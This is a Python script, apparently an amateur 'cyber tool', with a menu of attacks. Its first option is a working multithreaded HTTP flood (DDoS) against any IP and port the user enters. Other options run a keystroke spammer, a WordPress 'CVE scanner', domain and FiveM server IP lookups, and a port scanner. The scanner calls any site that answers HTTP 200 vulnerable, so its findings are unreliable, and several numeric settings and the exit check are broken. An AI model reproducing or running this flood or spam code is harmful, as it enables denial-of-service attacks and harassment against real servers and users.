import socket, requests
import random
import threading
from rich.console import Console
from rich.panel import Panel
from rich.progress import track


import pyautogui, time, os, pyfiglet
from termcolor import cprint, colored 
from colorama import Fore, Style, init
import threading

from queue import Queue
console = Console()
useragents=["Mozilla/5.0 (Android; Linux armv7l; rv:10.0.1) Gecko/20100101 Firefox/10.0.1 Fennec/10.0.1","Mozilla/5.0 (Android; Linux armv7l; rv:2.0.1) Gecko/20100101 Firefox/4.0.1 Fennec/2.0.1","Mozilla/5.0 (WindowsCE 6.0; rv:2.0.1) Gecko/20100101 Firefox/4.0.1",
"Mozilla/5.0 (X11; U; Linux i686; en-US; rv:1.9.0.3) Gecko/2008092816 Mobile Safari 1.1.3",    
"Mozilla/5.0 (Linux; U; Android 4.0.3; ko-kr; LG-L160L Build/IML74K) AppleWebkit/534.30 (KHTML, like Gecko) Version/4.0 Mobile Safari/534.30",
"Mozilla/5.0 (Linux; U; Android 4.0.3; de-ch; HTC Sensation Build/IML74K) AppleWebKit/534.30 (KHTML, like Gecko) Version/4.0 Mobile Safari/534.30",
"Mozilla/5.0 (Linux; U; Android 2.3; en-us) AppleWebKit/999+ (KHTML, like Gecko) Safari/999.9",
"Mozilla/5.0 (Linux; U; Android 2.3.5; zh-cn; HTC_IncredibleS_S710e Build/GRJ90) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.3.5; en-us; HTC Vision Build/GRI40) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.3.4; fr-fr; HTC Desire Build/GRJ22) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.3.4; en-us; T-Mobile myTouch 3G Slide Build/GRI40) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.3.3; zh-tw; HTC_Pyramid Build/GRI40) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.3.3; zh-tw; HTC_Pyramid Build/GRI40) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari",
"Mozilla/5.0 (Linux; U; Android 2.3.3; zh-tw; HTC Pyramid Build/GRI40) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.3.3; ko-kr; LG-LU3000 Build/GRI40) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.3.3; en-us; HTC_DesireS_S510e Build/GRI40) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.3.3; en-us; HTC_DesireS_S510e Build/GRI40) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile",
"Mozilla/5.0 (Linux; U; Android 2.3.3; de-de; HTC Desire Build/GRI40) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.3.3; de-ch; HTC Desire Build/FRF91) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.2; fr-lu; HTC Legend Build/FRF91) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.2; en-sa; HTC_DesireHD_A9191 Build/FRF91) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.2.1; fr-fr; HTC_DesireZ_A7272 Build/FRG83D) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.2.1; en-gb; HTC_DesireZ_A7272 Build/FRG83D) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1",
"Mozilla/5.0 (Linux; U; Android 2.2.1; en-ca; LG-P505R Build/FRG83) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1 ",
"Mozilla/5.0 (Windows NT 5.1; rv:5.0) Gecko/20100101 Firefox/5.0",
"Mozilla/5.0 (Windows NT 5.2; rv:10.0.1) Gecko/20100101 Firefox/10.0.1 SeaMonkey/2.7.1",
"Mozilla/5.0 (Windows NT 6.0) AppleWebKit/535.2 (KHTML, like Gecko) Chrome/15.0.874.120 Safari/535.2",
"Mozilla/5.0 (Windows NT 6.1) AppleWebKit/535.2 (KHTML, like Gecko) Chrome/18.6.872.0 Safari/535.2 UNTRUSTED/1.0 3gpp-gba UNTRUSTED/1.0",
"Mozilla/5.0 (Windows NT 6.1; rv:12.0) Gecko/20120403211507 Firefox/12.0",
"Mozilla/5.0 (Windows NT 6.1; rv:2.0.1) Gecko/20100101 Firefox/4.0.1",
"Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:2.0.1) Gecko/20100101 Firefox/4.0.1"
"Mozilla/5.0 (Android; Linux armv7l; rv:10.0.1) Gecko/20100101 Firefox/10.0.1 Fennec/10.0.1","Mozilla/5.0 (Android; Linux armv7l; rv:2.0.1) Gecko/20100101 Firefox/4.0.1 Fennec/2.0.1","Mozilla/5.0 (WindowsCE 6.0; rv:2.0.1) Gecko/20100101 Firefox/4.0.1",
"Mozilla/5.0 (Windows NT 5.1; rv:5.0) Gecko/20100101 Firefox/5.0",
"Mozilla/5.0 (Windows NT 5.2; rv:10.0.1) Gecko/20100101 Firefox/10.0.1 SeaMonkey/2.7.1",
"Mozilla/5.0 (Windows NT 6.0) AppleWebKit/535.2 (KHTML, like Gecko) Chrome/15.0.874.120 Safari/535.2",
"Mozilla/5.0 (Windows NT 6.1) AppleWebKit/535.2 (KHTML, like Gecko) Chrome/18.6.872.0 Safari/535.2 UNTRUSTED/1.0 3gpp-gba UNTRUSTED/1.0",
"Mozilla/5.0 (Windows NT 6.1; rv:12.0) Gecko/20120403211507 Firefox/12.0",
"Mozilla/5.0 (Windows NT 6.1; rv:2.0.1) Gecko/20100101 Firefox/4.0.1",
"Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:2.0.1) Gecko/20100101 Firefox/4.0.1",
"Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/534.27 (KHTML, like Gecko) Chrome/12.0.712.0 Safari/534.27",
"Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/535.1 (KHTML, like Gecko) Chrome/13.0.782.24 Safari/535.1",
"Mozilla/5.0 (Windows NT 6.2) AppleWebKit/536.3 (KHTML, like Gecko) Chrome/19.0.1061.1 Safari/536.3",
"Mozilla/5.0 (Windows; U; ; en-NZ) AppleWebKit/527  (KHTML, like Gecko, Safari/419.3) Arora/0.8.0",
"Mozilla/5.0 (Windows; U; Win98; en-US; rv:1.4) Gecko Netscape/7.1 (ax)",
"Mozilla/5.0 (Windows; U; Windows CE 5.1; rv:1.8.1a3) Gecko/20060610 Minimo/0.016"]
ref=['http://www.bing.com/search?q=',
'https://www.yandex.com/yandsearch?text=',
'https://duckduckgo.com/?q=']
acceptall=["Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\n",
"Accept-Encoding: gzip, deflate\r\n",
"Accept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\n",
"Accept: application/xml,application/xhtml+xml,text/html;q=0.9, text/plain;q=0.8,image/png,*/*;q=0.5\r\nAccept-Charset: iso-8859-1\r\n",
"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Encoding: br;q=1.0, gzip;q=0.8, *;q=0.1\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\n",
"Accept: image/jpeg, application/x-ms-application, image/gif, application/xaml+xml, image/pjpeg, application/x-ms-xbap, application/x-shockwave-flash, application/msword, */*\r\nAccept-Language: en-US,en;q=0.5\r\n",
"Accept: text/html, application/xhtml+xml, image/jxr, */*\r\nAccept-Encoding: gzip\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n"
"Accept-Charset: utf-8, iso-8859-1;q=0.5\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n",
"Accept-Language: en-US,en;q=0.5\r\n"
"Accept-Encoding: gzip, deflate\r\n",
"Accept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\n",
"Accept: application/xml,application/xhtml+xml,text/html;q=0.9, text/plain;q=0.8,image/png,*/*;q=0.5\r\nAccept-Charset: iso-8859-1\r\n",
"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Encoding: br;q=1.0, gzip;q=0.8, *;q=0.1\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\n",
"Accept: image/jpeg, application/x-ms-application, image/gif, application/xaml+xml, image/pjpeg, application/x-ms-xbap, application/x-shockwave-flash, application/msword, */*\r\nAccept-Language: en-US,en;q=0.5\r\n",
"Accept: text/html, application/xhtml+xml, image/jxr, */*\r\nAccept-Encoding: gzip\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n"
"Accept-Charset: utf-8, iso-8859-1;q=0.5\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n",
"Accept-Language: en-US,en;q=0.5\r\n"]

while True:
    console.print(Panel.fit("[bold cyan]Webixly Cyber Tool[/bold cyan]\nby @p4bl0.py", border_style="magenta"))





    os.system('cls' if os.name == 'nt'else 'clear')

    banner = pyfiglet.figlet_format("Cyber Tool ",font='ansi_shadow')
    cprint(banner, "cyan")
    console.print(Panel.fit("[bold cyan]Webixly Cyber Tool[/bold cyan]\nby @p4bl0.py", border_style="magenta"))

   
    time.sleep(2)
    def long_task():

        for step in track(range(100), description="[cyan]Loading, please wait...[/cyan]"):
           
           time.sleep(0.05)  
 
    console.print("[bold yellow]Starting the tool...[/bold yellow]")
    long_task()
    console.print("[bold green]Done! Tool is ready to use.[/bold green]")
    
 
    time.sleep(2)
    menu =[
     "-1) DDOS",
    "-2) Spam",
    "-3) venurability Scaner",
    "-4) ip finder",
    "-5) cfx finder",
    "-6) scan open port"
    
    ]
    for item in menu:
        cprint(f"{item}","green")
    
    time.sleep(2)

    
    x = input(colored("\n[$] Enter : ","magenta" ))
    
    if x == "1" :
        os.system('cls' if os.name == 'nt'else 'clear')
        time.sleep(1)

        cprint("""\n[!] Running the DDOS...
               
               
               """, "red")
        time.sleep(1)


        banner = pyfiglet.figlet_format("DDOS Tool ",font='ansi_shadow')
        cprint(banner, "cyan")
    
    
        ip = str(input('[═════Pablo attack═════] IP: '))
        port = int(input('[═════Pablo attack═════] Port: '))
        pack = int(9**99999)
        thread = int(99**9999999999999)
        
        def start():
            global useragents, ref, acceptall
            hh = random._urandom(31244)
            xx = int(0)
            useragen = "User-Agent: "+random.choice(useragents)+"\r\n"
            accept = random.choice(acceptall)
            reffer = "Referer: "+random.choice(ref)+str(ip) + "\r\n"
            content    = "Content-Type: application/x-www-form-urlencoded\r\n"
            length     = "Content-Length: 0 \r\nConnection: Keep-Alive\r\n"
            target_host = "GET / HTTP/1.1\r\nHost: {0}:{1}\r\n".format(str(ip), int(port))
            main_req  = target_host + useragen + accept + reffer + content + length + "\r\n"
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((str(ip),int(port)))
                    s.send(str.encode(main_req))
                    for i in range(pack):
                        s.send(str.encode(main_req))
                    xx += random.randint(0, int(pack))
                    print("[Pablo] Attacking {0}:{1} | Sent: {2}".format(str(ip), int(port), xx))
                except:
                    s.close()
                    print('[Pablo attack] Sent Attack')
        
        for x in range(thread):
            thred = threading.Thread(target=start)
            thred.start()
    
    if x == "2" :

        os.system('cls' if os.name == 'nt'else 'clear')
        time.sleep(1)

        cprint("""\n[!] Running the spamer...
               
               
               """, "blue")
        time.sleep(1)
        print("""
    
         .▄▄ ·  ▄▄▄· ▄▄▄· • ▌ ▄ ·.      ▄▄▄· ▄▄▄▄▄▄▄▄▄▄ ▄▄▄· ▄ •▄ 
         ▐█ ▀. ▐█ ▄█▐█ ▀█ ·██ ▐███▪    ▐█ ▀█ •██  •██  ▐█ ▀█ █▌▄▌▪
         ▄▀▀▀█▄ ██▀·▄█▀▀█ ▐█ ▌▐▌▐█·    ▄█▀▀█  ▐█.▪ ▐█.▪▄█▀▀█ ▐▀▀▄·
         ▐█▄▪▐█▐█▪·•▐█ ▪▐▌██ ██▌▐█▌    ▐█ ▪▐▌ ▐█▌· ▐█▌·▐█ ▪▐▌▐█.█▌
          ▀▀▀▀ .▀    ▀  ▀ ▀▀  █▪▀▀▀     ▀  ▀  ▀▀▀  ▀▀▀  ▀  ▀ ·▀  ▀
         
        """)
        message = input("message: ")
        duration = input("duration: ")
        repeats = input("repeats: ")
         
        time.sleep(5)
         
         
         
         
        for i in range(int(repeats)): 
             pyautogui.write(message)
             pyautogui.press('enter')
             time.sleep(int(duration))
    
    
    if x == "3":

        

            
        
        init(autoreset=True)
        
      
        os.system('cls' if os.name == 'nt' else 'clear')
        time.sleep(1)
        
        
        cprint("""\n[!] Running the WP VN scanner...\n
               
               """, "green")
        time.sleep(1)
        banner = pyfiglet.figlet_format("WP scaner ",font='ansi_shadow')
        cprint(banner, "cyan")
    
        cprint("   >>> Cyber Security Tool by @p4bl0.py <<<\n","yellow",attrs=["bold"])
        time.sleep(2)
        
        
        
        
        cve_checks = {
                      "CVE-2025-1783": "/wp-content/plugins/gallery-styles/",
                      "CVE-2025-1325": "/wp-content/plugins/wp-recall/",
                      "CVE-2025-0177": "/wp-content/plugins/javo-core/",
                      "CVE-2020-25213": "/wp-mobile-detector/upload.php",
                      "CVE-2018-20148": "/wp-content/uploads/",
                      "CVE-2017-100100": "/wp-json/wp/v2/media",
                      "CVE-2020-36326": "/wp-statistics/upload.php",
                      "CVE-2020-11023": "/wp-admin/admin-ajax.php",
                      "CVE-2019-8942": "/wp-content/themes/",
                      "CVE-2021-24157": "/wp-content/plugins/",
                      "CVE-2020-6030": "/wp-content/uploads/",
                      "CVE-2019-6979": "/wp-admin/admin-ajax.php",
                      "CVE-2020-7996": "/wp-content/themes/",
                      "CVE-2018-10052": "/wp-content/themes/",
                      "CVE-2024-9047": "/wp-content/plugins/wp-file-upload/wfu_file_downloader.php",
                      "CVE-2025-0365": "/wp-content/plugins/jupiterx-core/includes/extensions/raven/includes/modules/inline-svg/widgets/inline-svg.php",
                      "CVE-2025-2941": "/wp-admin/admin-ajax.php?action=wc-upload-file",
                      "CVE-2020-24186": "/wp-admin/admin-ajax.php?action=wmuUploadFiles",
                      "CVE-2023-30777": "/wp-admin/edit.php?post_type=acf-field-group&post_status=injectTest",  
                      "CVE-2024-13346": "/?rest_route=/wp/v2/&shortcode=test",  
                      "CVE-2024-27956": "/wp-content/plugins/wp-automatic/inc/csv.php?q=test&auth=0&integ=test",  
                      "CVE-2025-1648": "/wp-content/plugins/yawave/includes/shortcode.liveblog.php?lbid=1", 
                      "CVE-2024-12276": "/wp-content/plugins/ultimate-member/includes/core/class-uploader.php?filename=test", 
                      "CVE-2023-23488": "/pmpro/v1/order?code=test",  
                      "CVE-2023-23489": "/wp-admin/admin-ajax.php?action=edd_download_search&s=test",  
                  }

 
        
        
        def test_website(base_url):
            print(Fore.MAGENTA + f"\n[~] Starting scan on {base_url}...\n")
        
            for cve, path in cve_checks.items():
                try:
                    url = base_url.rstrip('/') + path
                    response = requests.get(url, timeout=5)
                    if response.status_code == 200:
                        print(Fore.GREEN + f"[+] {base_url} is vulnerable to {cve} — Path: {path}")
                        with open(f"{cve}.txt", "a") as f:
                            f.write(base_url + "\n")
                        break
                except Exception as e:
                    print(Fore.RED + f"[!] Error scanning {base_url}: {e}")
                    break
            else:
                print(Fore.YELLOW + f"[-] No known vulnerabilities found for {base_url}.")
        
     
        try:
            website = input(Fore.CYAN + "\n🌐 Enter the website URL (e.g. https://example.com): ").strip()
        
            if not website.startswith("http"):
                website = "http://" + website
        
            test_website(website)
        
            print(Fore.CYAN + "\n✅ Scan complete. Check output files for details if vulnerabilities found.\n")
        
        except KeyboardInterrupt:
            print(Fore.RED + "\n⛔ Scan canceled by user.")
        except Exception as e:
            print(Fore.RED + f"\n❌ Unexpected error: {e}")

        time.sleep(10)
        
    if x == "4":

        init(autoreset=True)
        
        # Clear screen
        os.system('cls' if os.name == 'nt' else 'clear')
        
        # Banner
        print(Fore.CYAN + Style.BRIGHT + """
           ╔═══════════════════════════════════════╗
           ║         🌐 Domain to IP Finder        ║
           ╚═══════════════════════════════════════╝
        """)
        
        domain = input(Fore.YELLOW + "🔹 Enter domain: " + Style.RESET_ALL)
        
        try:
            print(Fore.MAGENTA + "\n[⏳] Looking up IP address...\n")
            time.sleep(1.5)
            
            ip_address = socket.gethostbyname(domain)
            print(Fore.GREEN + f"✅ IP address of {domain} is: {ip_address}\n")
            
        except socket.gaierror:
            print(Fore.RED + "❌ The IP address for the site could not be found.")
            print(Fore.YELLOW + "⚠️ Please make sure the domain name is correct.\n")
            time.sleep(3) 
    elif x == "5" :
        
    
        init(autoreset=True)
        
        def clear_screen():
            os.system('cls' if os.name == 'nt' else 'clear')
        
        def get_fivem_server_info(cfx_id):
            api_url = f"https://servers-frontend.fivem.net/api/servers/single/{cfx_id}"
        
            try:
                response = requests.get(api_url, timeout=10)
                if response.status_code == 200:
                    data = response.json()
        
                    server_data = data.get("Data") or data.get("data")
                    if server_data:
                        endpoints = server_data.get("connectEndPoints", [])
                        hostname = server_data.get("hostname", "Unknown")
                        players = server_data.get("clients", "N/A")
                        max_players = server_data.get("sv_maxclients", "N/A")
        
                        if endpoints:
                            return {
                                "ip": endpoints[0],
                                "hostname": hostname,
                                "players": f"{players}/{max_players}"
                            }
                        else:
                            return {"error": "⚠️ No endpoints found in server data."}
        
                    return {"error": "❌ Server details not found in response."}
        
                elif response.status_code == 404:
                    return {"error": "❌ Server not found. Check the CFX ID."}
                else:
                    return {"error": f"⚠️ Unexpected error: {response.status_code}"}
        
            except requests.exceptions.RequestException as e:
                return {"error": f"❌ Network error: {e}"}
        
        
        if __name__ == "__main__":
            clear_screen()
            print(Fore.CYAN + Style.BRIGHT + """
           ╔═══════════════════════════════════════╗
           ║       🎮 FiveM Server Info Tool       ║
           ╚═══════════════════════════════════════╝
            """)
        
            cfx_id = input(Fore.YELLOW + "🔹 Enter CFX ID : " + Style.RESET_ALL).strip()
            print(Fore.MAGENTA + "\n[⏳] Fetching server details...\n")
            time.sleep(1.5)
        
            info = get_fivem_server_info(cfx_id)
        
            print(Fore.CYAN + "════════════════════════════════════════")
            print(Fore.GREEN + "🎯 FiveM Server Info:\n")
            if "error" in info:
                print(Fore.RED + info["error"])
            else:
                print(Fore.BLUE + f"   🌐 IP & Port : {Fore.WHITE}{info['ip']}")
                print(Fore.YELLOW + f"   🏷️ Hostname  : {Fore.WHITE}{info['hostname']}")
                print(Fore.MAGENTA + f"   👥 Players   : {Fore.WHITE}{info['players']}")
            print(Fore.CYAN + "════════════════════════════════════════\n")
                
            
                
        
        
    if    x=="6":
        os.system('cls' if os.name == 'nt'else 'clear')
        time.sleep(1)
        cprint("""\n[!] Running the Scaner...
               
               
               """, "red")
        os.system('cls' if os.name == 'nt'else 'clear')



        def scan_tcp(target, ports):
            print(colored(f"\n🔍 [TCP] Scanning {target} on ports: {ports}", "cyan"))
            open_tcp = []
        
            for port in ports:
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                    s.settimeout(0.5)
                    result = s.connect_ex((target, port))
                    if result == 0:
                        print(colored(f"✅ [TCP] Port {port} is OPEN", "green"))
                        open_tcp.append(port)
            
            return open_tcp
        
        def scan_udp(target, ports):
            print(colored(f"\n🔍 [UDP] Scanning {target} on ports: {ports}", "cyan"))
            open_udp = []
        
            for port in ports:
                with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
                    s.settimeout(1)
                    try:
                        s.sendto(b'', (target, port))
                        data, _ = s.recvfrom(1024)
                        print(colored(f"✅ [UDP] Port {port} seems OPEN or RESPONDING", "green"))
                        open_udp.append(port)
                    except socket.timeout:
                        print(colored(f"❓ [UDP] Port {port} is filtered or no response", "yellow"))
                    except Exception:
                        pass  
            
            return open_udp
        
        
        try:
            target = input(colored("\n[$] Enter target IP or Domain: ", "magenta")).strip()
        
            ports_input = input(colored("\n[$] Enter ports to scan (e.g. 80,443,21): ", "magenta"))
            
            ports = [int(p.strip()) for p in ports_input.split(",") if p.strip().isdigit()]
        
            if not ports:
                print(colored("❌ No valid ports entered.", "red"))
            else:
                open_tcp = scan_tcp(target, ports)
                open_udp = scan_udp(target, ports)
        
                print(colored(f"\n✅ Done scanning.", "yellow"))
                print(colored(f"🔓 Open TCP ports: {open_tcp}", "green"))
                print(colored(f"🔓 Open/Responsive UDP ports: {open_udp}", "cyan"))
        
        except ValueError:
            print(colored("❌ Invalid input format.", "red"))
        except KeyboardInterrupt:
            print(colored("\n⛔ Scan interrupted by user.", "red"))
        time.sleep(10)
        

            
                   
    time.sleep(5)   
    if x ==[1,2,3,4,5,6]:
        break

    
    else :
        print("wrong")